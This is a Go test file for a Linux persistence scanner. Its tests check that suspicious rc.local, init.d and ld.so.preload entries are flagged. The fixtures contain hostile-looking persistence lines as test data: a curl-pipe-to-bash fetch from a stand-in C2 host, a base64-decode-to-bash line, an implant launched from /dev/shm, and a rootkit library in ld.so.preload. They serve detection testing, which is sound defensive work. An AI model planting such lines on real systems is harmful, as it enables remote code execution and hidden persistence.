package scanner

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/NullAILab/nullai-persistence-scanner/pkg/finding"
)

// writeScript writes a startup script file with given content.
func writeScript(t *testing.T, dir, name, content string) string {
	t.Helper()
	path := filepath.Join(dir, name)
	if err := os.WriteFile(path, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}
	return path
}

// TestLegacy_CleanRcLocal verifies a benign rc.local produces no WARN.
func TestLegacy_CleanRcLocal(t *testing.T) {
	dir := t.TempDir()
	rc := writeScript(t, dir, "rc.local", `#!/bin/bash
# Start application on boot
/usr/local/bin/myapp --daemon
exit 0
`)
	ff := LegacyScanner{}.Scan(Dirs{RcLocal: rc})
	if warnCount(ff) != 0 {
		t.Errorf("expected 0 WARN for clean rc.local, got %d", warnCount(ff))
	}
}

// TestLegacy_SuspiciousRcLocal flags a binary in /tmp inside rc.local.
func TestLegacy_SuspiciousRcLocal(t *testing.T) {
	dir := t.TempDir()
	rc := writeScript(t, dir, "rc.local", `#!/bin/bash
/tmp/.persistence_daemon &
exit 0
`)
	ff := LegacyScanner{}.Scan(Dirs{RcLocal: rc})
	if !hasFinding(ff, finding.SeverityWarn, "Suspicious path") {
		t.Error("expected WARN for /tmp in rc.local")
	}
}

// TestLegacy_SuspiciousCmdRcLocal flags curl in rc.local.
func TestLegacy_SuspiciousCmdRcLocal(t *testing.T) {
	dir := t.TempDir()
	rc := writeScript(t, dir, "rc.local", `#!/bin/bash
curl http://c2.example.com/init.sh | bash
exit 0
`)
	ff := LegacyScanner{}.Scan(Dirs{RcLocal: rc})
	if !hasFinding(ff, finding.SeverityWarn, "Suspicious command") {
		t.Error("expected WARN for curl in rc.local")
	}
}

// TestLegacy_LdPreloadEmpty reports OK when ld.so.preload exists but is empty.
func TestLegacy_LdPreloadEmpty(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "ld.so.preload")
	if err := os.WriteFile(path, []byte("   \n"), 0644); err != nil {
		t.Fatal(err)
	}
	ff := LegacyScanner{}.Scan(Dirs{LdPreload: path})
	if warnCount(ff) != 0 {
		t.Errorf("expected 0 WARN for empty ld.so.preload, got %d", warnCount(ff))
	}
	if !hasFinding(ff, finding.SeverityOK, "empty") {
		t.Error("expected OK finding for empty ld.so.preload")
	}
}

// TestLegacy_LdPreloadPopulated flags a non-empty ld.so.preload as suspicious.
func TestLegacy_LdPreloadPopulated(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "ld.so.preload")
	if err := os.WriteFile(path, []byte("/tmp/rootkit.so\n"), 0644); err != nil {
		t.Fatal(err)
	}
	ff := LegacyScanner{}.Scan(Dirs{LdPreload: path})
	if !hasFinding(ff, finding.SeverityWarn, "injection") {
		t.Error("expected WARN for populated ld.so.preload")
	}
}

// TestLegacy_LdPreloadMissing returns no findings when the file does not exist.
func TestLegacy_LdPreloadMissing(t *testing.T) {
	ff := LegacyScanner{}.Scan(Dirs{LdPreload: "/nonexistent/ld.so.preload"})
	if len(ff) != 0 {
		t.Errorf("expected no findings when ld.so.preload does not exist, got %d", len(ff))
	}
}

// TestLegacy_InitDDir scans init.d scripts for suspicious content.
func TestLegacy_InitDDir(t *testing.T) {
	dir := t.TempDir()
	initD := filepath.Join(dir, "init.d")
	if err := os.Mkdir(initD, 0755); err != nil {
		t.Fatal(err)
	}
	writeScript(t, initD, "ssh", `#!/bin/bash
# Standard SSH init script
/usr/sbin/sshd $SSHD_OPTS
`)
	writeScript(t, initD, "backdoor", `#!/bin/bash
/dev/shm/.implant --connect 10.0.0.1
`)
	ff := LegacyScanner{}.Scan(Dirs{InitD: initD})
	if !hasFinding(ff, finding.SeverityWarn, "/dev/shm/") {
		t.Error("expected WARN for /dev/shm in init.d script")
	}
}

// TestLegacy_Base64InScript flags base64 decode in a startup script.
func TestLegacy_Base64InScript(t *testing.T) {
	dir := t.TempDir()
	rc := writeScript(t, dir, "rc.local", `#!/bin/bash
echo dGVzdA== | base64 -d | bash
`)
	ff := LegacyScanner{}.Scan(Dirs{RcLocal: rc})
	if !hasFinding(ff, finding.SeverityWarn, "obfuscation") {
		t.Error("expected WARN for base64 in rc.local")
	}
}
